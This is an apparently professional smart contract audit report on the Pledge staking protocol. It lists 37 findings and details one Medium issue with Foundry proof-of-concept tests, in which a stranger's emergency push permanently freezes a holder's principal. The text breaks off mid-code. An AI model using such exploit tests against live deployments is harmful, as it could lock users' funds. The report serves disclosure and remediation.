# 1. About Shieldify

Positioned as the first hybrid Web3 Security company, Shieldify shakes things up with a unique subscription-based auditing model that entitles the customer to unlimited audits within its duration, as well as top-notch service quality thanks to a disruptive 6-layered security approach. The company works with very well-established researchers in the space and has secured multiple millions in TVL across protocols, also can audit codebases written in Solidity, Vyper, Rust, Cairo, Move and Go.

Learn more about us at [shieldify.org](https://shieldify.org/).

# 2. Disclaimer

This security review does not guarantee bulletproof protection against a hack or exploit. Smart contracts are a novel technological feat with many known and unknown risks. The protocol, which this report is intended for, indemnifies Shieldify Security against any responsibility for any misbehavior, bugs, or exploits affecting the audited code during any part of the project's life cycle. It is also pivotal to acknowledge that modifications made to the audited code, including fixes for the issues described in this report, may introduce new problems and necessitate additional auditing.

# 3. About Pledge

Pledge is a staking-as-a-service protocol that lets any token project deploy its own reward system, called a Moat, without writing custom contracts. Holders stake, lock or burn the project's token in a Moat and earn Moat points, and the rewards the project funds are shared by those points. Version 4 is a non-upgradeable redesign that introduces a shared, per-chain set of contracts and a factory that deploys one Moat per project.

At a high level, the main functionalities are:

- Staking mints a transferable sToken (ERC-20) at 1 point per token
- Locking for 1 to 730 days mints a transferable Lockup NFT (ERC-721) with a 2.11x to 5x point multiplier, plus an early-exit penalty that decays linearly to zero
- Burning mints a non-transferable bToken (ERC-20) at 10 points per token, including a Merkle-based migration of V3 burns
- Reward tokens are streamed or distributed instantly by admins, with an optional NFT boost module that escrows approved NFTs to raise an account's points
- A platform Safe owns every Moat and can trigger a one-way emergency mode that waives fees and returns principal to holders

# 4. Risk Classification

|        Severity        | Impact: High | Impact: Medium | Impact: Low |
| :--------------------: | :----------: | :------------: | :---------: |
|  **Likelihood: High**  |   Critical   |      High      |   Medium    |
| **Likelihood: Medium** |     High     |     Medium     |     Low     |
|  **Likelihood: Low**   |    Medium    |      Low       |     Low     |

## 4.1 Impact

- **High** - results in a significant risk for the protocol’s overall well-being. Affects all or most users
- **Medium** - results in a non-critical risk for the protocol affects all or only a subset of users, but is still
  unacceptable
- **Low** - losses will be limited but bearable, and covers vectors similar to griefing attacks that can be easily repaired

## 4.2 Likelihood

- **High** - almost certain to happen and highly lucrative for execution by malicious actors
- **Medium** - still relatively likely, although only conditionally possible
- **Low** - requires a unique set of circumstances and poses non-lucrative cost-of-execution to rewards ratio for the actor

# 5. Security Review Summary

The security review lasted 10 days with a total of 160 hours dedicated to the audit by the Shieldify team.

Overall, the code is well-written. The audit report contributed by identifying three Medium, seventeen Low and seventeen Informational severity issues. They’re mainly related to emergency-mode return flows, rounding in reward and penalty accounting, NFT boost module escrow edge cases, compatibility with non-standard staking tokens, and gas bounds and documentation that understate real-world costs.

The Pledge team has done a great job with their test suite and provided support and responses to all of the questions that the Shieldify researchers had.

## 5.1 Protocol Summary

| **Project Name**             | Pledge                                                                                                                             |
| ---------------------------- | ---------------------------------------------------------------------------------------------------------------------------------- |
| **Repository**               | [pledge](https://github.com/0xminerminer/pledge)                                                                                   |
| **Type of Project**          | Staking-as-a-Service, Staking & Reward Distribution Protocol                                                                       |
| **Security Review Timeline** | 10 days                                                                                                                            |
| **Review Commit Hash**       | [339c158a53d8e9be954fca0d9809aa4194871e85](https://github.com/0xminerminer/moats-v4/tree/339c158a53d8e9be954fca0d9809aa4194871e85) |
| **Fixes Review Commit Hash** | [d4084d0eb2906d86e7bde0d82417438789f20254](https://github.com/0xminerminer/pledge/tree/d4084d0eb2906d86e7bde0d82417438789f20254)   |

## 5.2 Scope

The following smart contracts were in the scope of the security review:

| File                          | nSLOC |
| ----------------------------- | :---: |
| src/MoatReceiptToken.sol      |  50   |
| src/MoatV4.sol                |  343  |
| src/MoatLockNFT.sol           |  60   |
| src/MoatBase.sol              |  561  |
| src/MoatV4Admin.sol           |  331  |
| src/NftBoostModule.sol        |  71   |
| src/FeeConfig.sol             |  25   |
| src/MoatLens.sol              |  53   |
| src/PositionRenderer.sol      |  119  |
| src/factory/MoatFactoryV4.sol |  136  |
| src/factory/MoatDeployers.sol |  43   |
| Total                         | 1792  |

# 6. Findings Summary

The following number of issues have been identified, sorted by their severity:

- **Medium** issues: 3
- **Low** issues: 17
- **Info** issues: 17

| **ID** | **Title**                                                                                                                                                                                            | **Severity** |  **Status**  |
| :----: | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :----------: | :----------: |
| [M-01] | Failed Emergency Pushes Can Permanently Lock Principal                                                                                                                                               |    Medium    |    Fixed     |
| [M-02] | A Lock Pays Out Only in One Transfer of Its Whole Amount, so With an ERC-404 v1 Staking Token Whose Owner Whitelists the Moat, Large Locks Can Be Created but Never Exited                           |    Medium    |    Fixed     |
| [M-03] | Double Flooring Undercharges Early Exits: Timed Exits Skip Nearly 1 bp of Principal, Split Locks Skip One Unit Each (R-14 Fixed Only the Fee)                                                        |    Medium    |    Fixed     |
| [L-01] | `deployMoat()` Has No Caller-Side Limit on the Deployment Fee                                                                                                                                        |     Low      |    Fixed     |
| [L-02] | NFT Boost Escrow Can Trap Vested Tokens                                                                                                                                                              |     Low      | Acknowledged |
| [L-03] | Third-Party Checkpoints Can Discard Fractional Rewards                                                                                                                                               |     Low      |    Fixed     |
| [L-04] | Full-Balance Claims Can Strand Earned Rewards                                                                                                                                                        |     Low      |    Fixed     |
| [L-05] | Rounded Reward Snapshots Can Credit More Rewards Than Were Funded                                                                                                                                    |     Low      |    Fixed     |
| [L-06] | Staking-Token Transfer Limits Can Block Early Lock Exits                                                                                                                                             |     Low      |    Fixed     |
| [L-07] | Token Aliases Can Bypass Surplus Reserve Checks                                                                                                                                                      |     Low      |    Fixed     |
| [L-08] | Deposits Lack a Minimum Amount Credited                                                                                                                                                              |     Low      |    Fixed     |
| [L-09] | The Factory and FeeConfig Can Permanently Renounce Ownership                                                                                                                                         |     Low      |    Fixed     |
| [L-10] | Holder-Indexed LP Trading Fees Become Permanently Inaccessible While Held by a Moat                                                                                                                  |     Low      | Acknowledged |
| [L-11] | Approved Collections Can Leave Permanent Boosts After Removing NFTs From Escrow                                                                                                                      |     Low      |    Fixed     |
| [L-12] | Another Moat's Lockup NFT Can Be Listed as a Boost Collection, Permanently Stranding the Lock's Rewards in the Boost Module                                                                          |     Low      |    Fixed     |
| [L-13] | R-11 Only Stops 1-Wei Griefing: Open Funders With Remainders Above 0.1% of the Admin's Next Funding Can Indefinitely Block Shorter Admin Streams                                                     |     Low      |    Fixed     |
| [L-14] | A V3 Migration Moat Opens With Deposits On While Burners Hold No Points Until They Claim, so Early Stakers Take the Burners' Rewards Streamed Before the Claims                                      |     Low      |    Fixed     |
| [L-15] | The Documented ~5.0M Gas Bound for an NFT Boost Change Is Measured With Unfunded Reward Tokens: With Funded Tokens, a Holder's Boost-NFT Unstake Needs up to 26M Gas and Exceeds a 10M Helicon Block |     Low      |    Fixed     |
| [L-16] | `previewEarlyExit()` Quotes the Full Early-Exit Penalty During an Emergency and a Free Exit After a Lock's End, While the Real Exits Pay 100% and Charge the 0.5% Fee                                |     Low      |    Fixed     |
| [L-17] | `enterEmergency()` Makes Every Unexpired Lock Redeemable at Full Principal but Leaves Lockup NFT Metadata and Transfers Unchanged, so Listings Posted Before It Are Filled at the Old Price          |     Low      |    Fixed     |
| [I-01] | `deployMoat()` Launch Configurations Can Exceed the 10M-Gas Block                                                                                                                                    |     Info     |    Fixed     |
| [I-02] | Historical Accumulator Views Return Zero or Revert on Days Without Snapshots                                                                                                                         |     Info     |    Fixed     |
| [I-03] | `claimFailedReturn()` Clears Parked Balances Without Emitting an Event                                                                                                                               |     Info     |    Fixed     |
| [I-04] | Lock Attachment Changes Are Not Announced Through ERC-4906                                                                                                                                           |     Info     |    Fixed     |
| [I-05] | Lock Metadata Drops Fractional Amounts for One-Decimal Staking Tokens                                                                                                                                |     Info     |    Fixed     |
| [I-06] | `effectivePoints()` Includes Expired Lock Bonuses Until Synchronization                                                                                                                              |     Info     |    Fixed     |
| [I-07] | sTokens Recovered From the Moat Leave Their Accrued Rewards Permanently Stranded                                                                                                                     |     Info     |    Fixed     |
| [I-08] | Per-Day Point Fields Can Block New Locks and Boost Increases at Extreme Supplies                                                                                                                     |     Info     |    Fixed     |
| [I-09] | Emergency Return Pushes Skip EIP-7702 Delegated EOAs                                                                                                                                                 |     Info     |    Fixed     |
| [I-10] | NFT Boost Toggles Immediately Change Existing Holders' Shares of Active Streams                                                                                                                      |     Info     | Acknowledged |
| [I-11] | Documented `syncUpTo()` and Lock-Detachment Gas Costs Are Substantially Understated                                                                                                                  |     Info     |    Fixed     |
| [I-12] | `renotifyUndistributed()` Emits Recycled Rewards as New Funding                                                                                                                                      |     Info     |    Fixed     |
| [I-13] | `moats()` Can Overflow Instead of Returning the Remaining Deployments                                                                                                                                |     Info     |    Fixed     |
| [I-14] | The Platform Safe Can Permanently Activate V4 Emergency Mode and Sweep Unstreamed Rewards                                                                                                            |     Info     |    Fixed     |
| [I-15] | `setRewardRecipient()` Accepts the Moat and Its Own Contracts: A Mistaken Recipient Turns Emergency Principal Into Surplus the Safe Must Refund by Hand, or Strands It for Good                      |     Info     |    Fixed     |
| [I-16] | R-04 Refuses Only a Moat's Own Receipts, so a Moat Can Hold Another Moat's sTokens as Its Staking or Reward Token and Strand That Moat's Rewards for Good                                            |     Info     |    Fixed     |
| [I-17] | Receipt Names and Symbols Carry the Staking Token's Raw Symbol, so the Markup R-13 Removed From the Lockup NFT Metadata Still Reaches Wallets and Marketplaces Through the Receipts' Names           |     Info     |    Fixed     |

# 7. Findings

# [M-01] Failed Emergency Pushes Can Permanently Lock Principal

## Severity

Medium Risk

## Description

In emergency mode, a holder can use `unstake(amount)` to withdraw their stake in smaller amounts or `exitLock(id)` to withdraw one lock at a time. This lets them keep individual withdrawals within the staking token’s transfer limit.

Once the Safe enables emergency mode, anyone can also push returns through `emergencyReturnHolders()` or `emergencyReturnLocks()`. A stake push burns the holder’s entire sToken balance before trying to transfer the principal. A lock push closes each selected lock before trying to return its principal. Both paths limit each transfer attempt to 100,000 gas.

If a transfer fails, the push still completes. The sTokens stay burned or the lock stays closed, and the unpaid principal is added to `failedReturn[token][holder]`. All failed transfers for the same holder and token accumulate in that one balance.

`claimFailedReturn()` then tries to pay the entire balance in one transfer. If the balance exceeds a fixed transfer limit that applies to every recipient, both retrying and changing the recipient still leave the claim too large. The push has removed the holder’s original withdrawal options, and the Moat offers no way to claim the unpaid principal in parts.

## Location of Affected Code

File: [src/MoatV4Admin.sol#L341-L363](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L341-L363)

```solidity
function emergencyReturnLocks(uint256[] calldata lockIds) external viaMoat nonReentrant {
    // code
    for (uint256 i; i < lockIds.length; ++i) {
        // code
        _deliver(st, h, _closePosition(id, h), true);
    }
}

/// Anyone (push) may process holders. Funds go to each holder, never the caller.
/// Run emergencyReturnLocks first so lock rewards are included.
function emergencyReturnHolders(address[] calldata holders) external viaMoat nonReentrant {
    if (!emergency) revert NotEmergency();
    _updateGlobal();
    for (uint256 i; i < holders.length; ++i) {
        if (_skipPush(holders[i])) continue;
        _returnAccount(holders[i], true);
    }
}
```

File: [src/MoatV4Admin.sol#L367-L373](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L367-L373)

```solidity
function claimFailedReturn(address token) external viaMoat nonReentrant {
    uint256 amt = failedReturn[token][msg.sender];
    if (amt == 0) revert ZeroAmount();
    failedReturn[token][msg.sender] = 0;
    failedReturnTotal[token] -= amt;
    IERC20(token).safeTransfer(recipientOf(msg.sender), amt);
}
```

File: [src/MoatV4Admin.sol#L375-L396](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L375-L396)

```solidity
function _returnAccount(address holder, bool push) internal {
    IReceiptToken st = _sToken();
    uint256 staked = st.balanceOf(holder);
    if (staked > 0) {
        st.burnFrom(holder, staked); // checkpoints the holder via onBalanceMove
        _deliver(address(_stakingToken()), holder, staked, push);
        // code
}
```

File: [src/MoatV4Admin.sol#L399-L414](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L399-L414)

```solidity
function _deliver(address token, address holder, uint256 amount, bool push) internal {
    // code
    if (_tryTransfer(token, to, amount, 100_000)) {
        emit EmergencyReturned(holder, token, amount);
    } else {
        failedReturn[token][holder] += amount;
        failedReturnTotal[token] += amount;
        emit EmergencyReturnFailed(holder, token, amount);
    }
}
```

## Impact

Once the Safe enables emergency mode, anyone can push a return for an eligible holder. If a failed push leaves the holder’s unpaid balance above an immutable transfer limit that applies to every recipient, the principal is permanently stuck in the Moat. The holder must claim the full balance in one transfer and can no longer withdraw it in parts.

## Proof of Concept

Save the files below in `test/audit/` and run:

```bash
forge test --match-path test/audit/M01_PushFreeze.t.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {MoatReceiptToken} from "../../src/MoatReceiptToken.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";
import {M01_ERC404} from "./M01_ERC404.sol";

/// [M-01] In emergency anyone may push a holder's position back (emergencyReturnHolders). The push burns the holder's
/// whole sToken balance and sends it in ONE transfer capped at 100k gas; when that fails, the whole amount is
/// parked in failedReturn, and claimFailedReturn can only pay it in ONE transfer. For a staking token whose
/// transfer cost grows with the amount (ERC-404, a type the team fork-tests), a balance the holder could always
/// unstake in parts becomes a single transfer that no block can hold.
contract M01_PushFreezeTest is Test {
    uint256 constant HELICON_BLOCK = 10_000_000; // Avalanche C-Chain / Blaze / Grotto at the default rate
    uint256 constant ETH_TX_CAP = 16_777_216; // EIP-7825 per-transaction cap (Fusaka)

    ProtocolDeploy.Protocol p;
    M01_ERC404 token;
    MockERC20 reward;
    MoatV4 moat;
    MoatReceiptToken sTok;
    address safe = makeAddr("platformSafe");
    address project = makeAddr("project");
    address whale = makeAddr("whale");
    address alice = makeAddr("alice");
    address eve = makeAddr("eve");

    function setUp() public {
        vm.warp(1_000 days);
        p = ProtocolDeploy.deploy(safe, makeAddr("feeRecipient"));
        token = new M01_ERC404();
        reward = new MockERC20("Reward", "RWD", 18);
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        prm.rewardTokens = new address[](1);
        prm.rewardTokens[0] = address(reward);
        vm.prank(project);
        moat = MoatV4(p.factory.deployMoat(prm).moat);
        sTok = MoatReceiptToken(address(moat.sToken()));

        token.mintERC20(whale, 1_000e18); // 1,000 whole units = 1,000 NFTs
        token.mintERC20(alice, 50e18);
        vm.prank(whale);
        token.approve(address(moat), type(uint256).max);
        vm.prank(alice);
        token.approve(address(moat), type(uint256).max);

        // The whale builds a 1,000-unit stake in five deposits; each must fit a block.
        for (uint256 i; i < 5; ++i) {
            vm.prank(whale);
            uint256 g = gasleft();
            moat.stake(200e18);
            uint256 used = g - gasleft();
            assertLt(used, HELICON_BLOCK, "each deposit fits a 10M block");
            if (i == 4) emit log_named_uint("gas of one 200-unit stake               ", used);
        }
        vm.prank(alice);
        moat.stake(50e18);
        assertEq(sTok.balanceOf(whale), 1_000e18);
        assertEq(token.erc721BalanceOf(address(moat)), 1_050, "the Moat holds one NFT per staked unit");

        vm.prank(safe);
        MoatV4Admin(address(moat)).enterEmergency();
    }

    function _claimFailedWith(uint256 gasLimit) internal returns (bool ok) {
        vm.prank(whale);
        (ok,) = address(moat).call{gas: gasLimit}(abi.encodeCall(MoatV4Admin.claimFailedReturn, (address(token))));
    }

    /// Baseline: without anyone's push, the whale leaves in parts that each fit a block.
    function test_M03_Baseline_WhaleUnstakesInParts() public {
        uint256 worst;
        for (uint256 i; i < 5; ++i) {
            vm.prank(whale);
            uint256 g = gasleft();
            moat.unstake(200e18);
            uint256 used = g - gasleft();
            if (used > worst) worst = used;
        }
        emit log_named_uint("worst gas of one 200-unit unstake       ", worst);
        assertLt(worst, HELICON_BLOCK);
        assertEq(token.balanceOf(whale), 1_000e18, "all principal back (no fee in emergency)");
    }

    /// Attack: a stranger's push turns the stake into one parked amount that no block can carry.
    function test_M03_StrangerPushFreezesTheWhalesPrincipal() public {
        address[] memory hs = new address[](1);
        hs[0] = whale;
        vm.prank(eve);
        uint256 g = gasleft();
        MoatV4Admin(address(moat)).emergencyReturnHolders(hs);
        emit log_named_uint("gas eve pays for the push               ", g - gasleft());

        assertEq(sTok.balanceOf(whale), 0, "the whole stake was burned");
        assertEq(token.balanceOf(whale), 0, "nothing arrived");
        assertEq(MoatV4Admin(address(moat)).failedReturn(address(token), whale), 1_000e18, "all parked as one amount");

        // The only way out pays all 1,000 units in one transfer.
        uint256 snap = vm.snapshotState();
        vm.prank(whale);
        g = gasleft();
        MoatV4Admin(address(moat)).claimFailedReturn(address(token));
        uint256 need = g - gasleft();
        vm.revertToState(snap);
        emit log_named_uint("gas claimFailedReturn needs             ", need);
        assertGt(need, ETH_TX_CAP, "more than one transaction may use on Ethereum");

        assertFalse(_claimFailedWith(HELICON_BLOCK), "does not fit a 10M block");
        assertFalse(_claimFailedWith(ETH_TX_CAP), "does not fit Ethereum's per-tx cap");

        // Self-exemption and another recipient do not help: the Moat's side still moves 1,000 NFTs.
        vm.prank(whale);
        token.setSelfERC721TransferExempt(true);
        assertFalse(_claimFailedWith(HELICON_BLOCK), "exempt recipient: still too big");
        vm.prank(whale);
        moat.setRewardRecipient(address(new M01_Holder()));
        assertFalse(_claimFailedWith(HELICON_BLOCK), "contract recipient: still too big");

        // Nor can the token's owner exempt the Moat: that walks every NFT the Moat holds.
        (bool ok,) = address(token).call{gas: HELICON_BLOCK}(
            abi.encodeCall(M01_ERC404.setERC721TransferExempt, (address(moat), true))
        );
        assertFalse(ok, "exempting the Moat does not fit a block either");
        assertEq(MoatV4Admin(address(moat)).failedReturn(address(token), whale), 1_000e18, "still parked");
    }

    /// How large a stake has to be: the parked amount above which claimFailedReturn no longer fits.
    function test_M03_Threshold() public {
        uint256[4] memory sizes = [uint256(100e18), 200e18, 300e18, 400e18];
        for (uint256 k; k < sizes.length; ++k) {
            uint256 snap = vm.snapshotState();
            // unstake down to the size being measured, then push
            vm.prank(whale);
            moat.unstake(1_000e18 - sizes[k] > 200e18 ? 200e18 : 1_000e18 - sizes[k]);
            uint256 left = sTok.balanceOf(whale);
            while (left > sizes[k]) {
                uint256 part = left - sizes[k] > 200e18 ? 200e18 : left - sizes[k];
                vm.prank(whale);
                moat.unstake(part);
                left = sTok.balanceOf(whale);
            }
            address[] memory hs = new address[](1);
            hs[0] = whale;
            vm.prank(eve);
            MoatV4Admin(address(moat)).emergencyReturnHolders(hs);
            vm.prank(whale);
            uint256 g = gasleft();
            MoatV4Admin(address(moat)).claimFailedReturn(address(token));
            uint256 used = g - gasleft();
            emit log_named_uint("parked units", sizes[k] / 1e18);
            emit log_named_uint("  claimFailedReturn gas", used);
            vm.revertToState(snap);
        }
    }
}

contract M01_Holder {}

/// Anti-whale token: no single transfer may move more than 1% of the supply (ownership renounced at launch, so
/// nobody can exclude an address any more). A common pattern among the project tokens a staking platform serves.
contract M01_MaxTxToken {
    string public name = "AntiWhale";
    string public symbol = "AW";
    uint8 public constant decimals = 18;
    uint256 public totalSupply;
    uint256 public maxTx;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    event Transfer(address indexed from, address indexed to, uint256 amount);

    constructor(address[] memory holders, uint256[] memory amounts) {
        for (uint256 i; i < holders.length; ++i) {
            balanceOf[holders[i]] += amounts[i];
            totalSupply += amounts[i];
        }
        maxTx = totalSupply / 100;
    }

    function approve(address s, uint256 v) external returns (bool) {
        allowance[msg.sender][s] = v;
        return true;
    }

    function transfer(address to, uint256 v) external returns (bool) {
        _t(msg.sender, to, v);
        return true;
    }

    function transferFrom(address f, address to, uint256 v) external returns (bool) {
        uint256 a = allowance[f][msg.sender];
        if (a != type(uint256).max) allowance[f][msg.sender] = a - v;
        _t(f, to, v);
        return true;
    }

    function _t(address f, address to, uint256 v) internal {
        require(v <= maxTx, "max tx");
        balanceOf[f] -= v;
        balanceOf[to] += v;
        emit Transfer(f, to, v);
    }
}

contract M01_PushFreezeMaxTxTest is Test {
    ProtocolDeploy.Protocol p;
    M01_MaxTxToken token;
    MoatV4 moat;
    MoatReceiptToken sTok;
    address safe = makeAddr("platformSafe");
    address project = makeAddr("project");
    address whale = makeAddr("whale");
    address eve = makeAddr("eve");

    function setUp() public {
        vm.warp(1_000 days);
        p = ProtocolDeploy.deploy(safe, makeAddr("feeRecipient"));
        address[] memory hs = new address[](2);
        hs[0] = whale;
        hs[1] = project;
        uint256[] memory am = new uint256[](2);
        am[0] = 30_000_000e18; // 3% of a 1B supply
        am[1] = 970_000_000e18;
        token = new M01_MaxTxToken(hs, am);
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        vm.prank(project);
        moat = MoatV4(p.factory.deployMoat(prm).moat);
        sTok = MoatReceiptToken(address(moat.sToken()));
        vm.startPrank(whale);
        token.approve(address(moat), type(uint256).max);
        for (uint256 i; i < 3; ++i) {
            moat.stake(10_000_000e18); // three deposits of 1% each (the most one transfer may move)
        }
        vm.stopPrank();
        vm.prank(safe);
        MoatV4Admin(address(moat)).enterEmergency();
    }

    function test_M03_MaxTx_Baseline_UnstakeInParts() public {
        vm.startPrank(whale);
        for (uint256 i; i < 3; ++i) {
            moat.unstake(10_000_000e18);
        }
        vm.stopPrank();
        assertEq(token.balanceOf(whale), 30_000_000e18, "all principal back");
    }

    function test_M03_MaxTx_StrangerPushFreezesPrincipal() public {
        address[] memory hs = new address[](1);
        hs[0] = whale;
        vm.prank(eve);
        MoatV4Admin(address(moat)).emergencyReturnHolders(hs);
        assertEq(sTok.balanceOf(whale), 0, "stake burned");
        assertEq(MoatV4Admin(address(moat)).failedReturn(address(token), whale), 30_000_000e18, "parked as one amount");

        vm.prank(whale);
        vm.expectRevert(bytes("max tx"));
        MoatV4Admin(address(moat)).claimFailedReturn(address(token));
        vm.prank(whale);
        moat.setRewardRecipient(makeAddr("otherWallet"));
        vm.prank(whale);
        vm.expectRevert(bytes("max tx"));
        MoatV4Admin(address(moat)).claimFailedReturn(address(token));
        emit log_named_decimal_uint("whale principal frozen for good", 30_000_000e18, 18);
    }
}

/// The same through locks (ERC-404): each lock was deposited, and can be exited, in one transaction that fits a
/// 10M block. A stranger's emergencyReturnLocks over all of them fails each push at the 100k stipend and adds
/// every amount into ONE failedReturn entry, which no block can carry.
contract M01_PushFreezeLocksTest is Test {
    uint256 constant HELICON_BLOCK = 10_000_000;
    ProtocolDeploy.Protocol p;
    M01_ERC404 token;
    MoatV4 moat;
    address safe = makeAddr("platformSafe");
    address project = makeAddr("project");
    address whale = makeAddr("whale");
    address eve = makeAddr("eve");
    uint256[] ids;

    function setUp() public {
        vm.warp(1_000 days);
        p = ProtocolDeploy.deploy(safe, makeAddr("feeRecipient"));
        token = new M01_ERC404();
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        vm.prank(project);
        moat = MoatV4(p.factory.deployMoat(prm).moat);
        token.mintERC20(whale, 800e18);
        vm.prank(whale);
        token.approve(address(moat), type(uint256).max);
        for (uint256 i; i < 4; ++i) {
            vm.prank(whale);
            uint256 g = gasleft();
            ids.push(moat.lock(200e18, 365 days)); // four 200-unit locks
            assertLt(g - gasleft(), HELICON_BLOCK, "each lock fits a block");
        }
        vm.prank(safe);
        MoatV4Admin(address(moat)).enterEmergency();
    }

    function test_M03_Locks_Baseline_EachExitsOnItsOwn() public {
        uint256 worst;
        for (uint256 i; i < 4; ++i) {
            vm.prank(whale);
            uint256 g = gasleft();
            moat.exitLock(ids[i]);
            uint256 used = g - gasleft();
            if (used > worst) worst = used;
        }
        emit log_named_uint("worst gas of one lock exit", worst);
        assertLt(worst, HELICON_BLOCK);
        assertEq(token.balanceOf(whale), 800e18);
    }

    function test_M03_Locks_StrangerPushMergesThemIntoOneFrozenAmount() public {
        vm.prank(eve);
        MoatV4Admin(address(moat)).emergencyReturnLocks(ids);
        uint256 parked = MoatV4Admin(address(moat)).failedReturn(address(token), whale);
        assertEq(parked, 800e18, "four locks parked as one amount");
        uint256 snap = vm.snapshotState();
        vm.prank(whale);
        uint256 g = gasleft();
        MoatV4Admin(address(moat)).claimFailedReturn(address(token));
        uint256 need = g - gasleft();
        vm.revertToState(snap);
        emit log_named_uint("gas claimFailedReturn needs", need);
        vm.prank(whale);
        (bool ok,) = address(moat).call{gas: HELICON_BLOCK}(
            abi.encodeCall(MoatV4Admin.claimFailedReturn, (address(token)))
        );
        assertFalse(ok, "no 10M block can carry it");
    }
}
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {DoubleEndedQueue} from "@openzeppelin/contracts/utils/structs/DoubleEndedQueue.sol";

/// Follows Pandora Labs' ERC404 v2 (ERC404.sol) for everything an ERC-20 transfer touches: the owned stacks,
/// packed `_ownedData` (owner + index), the bank queue, `_transferERC721`, `_retrieveOrMintERC721`,
/// `_withdrawAndStoreERC721`, the four exemption cases of `_transferERC20WithERC721`, and self-exemption.
/// Only the ERC-721 approval / transfer entry points are left out (the Moat only uses the ERC-20 path).
contract M01_ERC404 {
    using DoubleEndedQueue for DoubleEndedQueue.Bytes32Deque;

    event Transfer(address indexed from, address indexed to, uint256 amount);
    event ERC721Transfer(address indexed from, address indexed to, uint256 indexed id);

    DoubleEndedQueue.Bytes32Deque private _storedERC721Ids;
    string public name = "Pandora-like";
    string public symbol = "P404";
    uint8 public constant decimals = 18;
    uint256 public constant units = 1e18;
    uint256 public totalSupply;
    uint256 public minted;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    mapping(uint256 => address) public getApproved;
    mapping(uint256 => uint256) internal _ownedData;
    mapping(address => uint256[]) internal _owned;
    mapping(address => bool) internal _erc721TransferExempt;

    uint256 internal constant _BITMASK_ADDRESS = (1 << 160) - 1;
    uint256 internal constant _BITMASK_OWNED_INDEX = ((1 << 96) - 1) << 160;
    uint256 public constant ID_ENCODING_PREFIX = 1 << 255;

    function erc721TransferExempt(address t) public view returns (bool) {
        return t == address(0) || _erc721TransferExempt[t];
    }

    function erc721BalanceOf(address o) public view returns (uint256) {
        return _owned[o].length;
    }

    function approve(address spender, uint256 value) external returns (bool) {
        allowance[msg.sender][spender] = value;
        return true;
    }

    function transfer(address to, uint256 value) external returns (bool) {
        require(to != address(0), "InvalidRecipient");
        return _transferERC20WithERC721(msg.sender, to, value);
    }

    function transferFrom(address from, address to, uint256 value) external returns (bool) {
        require(value < ID_ENCODING_PREFIX, "ERC-721 path not modelled");
        require(to != address(0), "InvalidRecipient");
        uint256 allowed = allowance[from][msg.sender];
        if (allowed != type(uint256).max) allowance[from][msg.sender] = allowed - value;
        return _transferERC20WithERC721(from, to, value);
    }

    /// Test helper standing in for the token's initial distribution (ERC404 `_mintERC20`).
    function mintERC20(address to, uint256 value) external {
        _transferERC20WithERC721(address(0), to, value);
    }

    /// Owner-only in Pandora's example; open here so tests can show what it would cost.
    function setERC721TransferExempt(address t, bool state) external {
        _setERC721TransferExempt(t, state);
    }

    function setSelfERC721TransferExempt(bool state) external {
        _setERC721TransferExempt(msg.sender, state);
    }

    function _transferERC20(address from_, address to_, uint256 value_) internal {
        if (from_ == address(0)) totalSupply += value_;
        else balanceOf[from_] -= value_;
        unchecked {
            balanceOf[to_] += value_;
        }
        emit Transfer(from_, to_, value_);
    }

    function _transferERC721(address from_, address to_, uint256 id_) internal {
        if (from_ != address(0)) {
            delete getApproved[id_];
            uint256 updatedId = _owned[from_][_owned[from_].length - 1];
            if (updatedId != id_) {
                uint256 updatedIndex = _getOwnedIndex(id_);
                _owned[from_][updatedIndex] = updatedId;
                _setOwnedIndex(updatedId, updatedIndex);
            }
            _owned[from_].pop();
        }
        if (to_ != address(0)) {
            _setOwnerOf(id_, to_);
            _owned[to_].push(id_);
            _setOwnedIndex(id_, _owned[to_].length - 1);
        } else {
            delete _ownedData[id_];
        }
        emit ERC721Transfer(from_, to_, id_);
    }

    function _transferERC20WithERC721(address from_, address to_, uint256 value_) internal returns (bool) {
        uint256 senderBefore = balanceOf[from_];
        uint256 receiverBefore = balanceOf[to_];
        _transferERC20(from_, to_, value_);
        bool fromExempt = erc721TransferExempt(from_);
        bool toExempt = erc721TransferExempt(to_);
        if (fromExempt && toExempt) {
            // Case 1: nothing to do.
        } else if (fromExempt) {
            // Case 2: the receiver gets an NFT from the bank / a fresh mint per whole unit gained.
            uint256 n = (balanceOf[to_] / units) - (receiverBefore / units);
            for (uint256 i; i < n; ++i) {
                _retrieveOrMintERC721(to_);
            }
        } else if (toExempt) {
            // Case 3: the sender's NFTs go to the bank per whole unit lost.
            uint256 n = (senderBefore / units) - (balanceOf[from_] / units);
            for (uint256 i; i < n; ++i) {
                _withdrawAndStoreERC721(from_);
            }
        } else {
            // Case 4: whole units move as NFTs; fractional parts may withdraw / retrieve one more.
            uint256 nftsToTransfer = value_ / units;
            for (uint256 i; i < nftsToTransfer; ++i) {
                uint256 indexOfLastToken = _owned[from_].length - 1;
                uint256 tokenId = _owned[from_][indexOfLastToken];
                _transferERC721(from_, to_, tokenId);
            }
            uint256 fractionalAmount = value_ % units;
            if ((senderBefore - fractionalAmount) / units < (senderBefore / units)) {
                _withdrawAndStoreERC721(from_);
            }
            if (((balanceOf[to_] / units) - (receiverBefore / units)) > nftsToTransfer) {
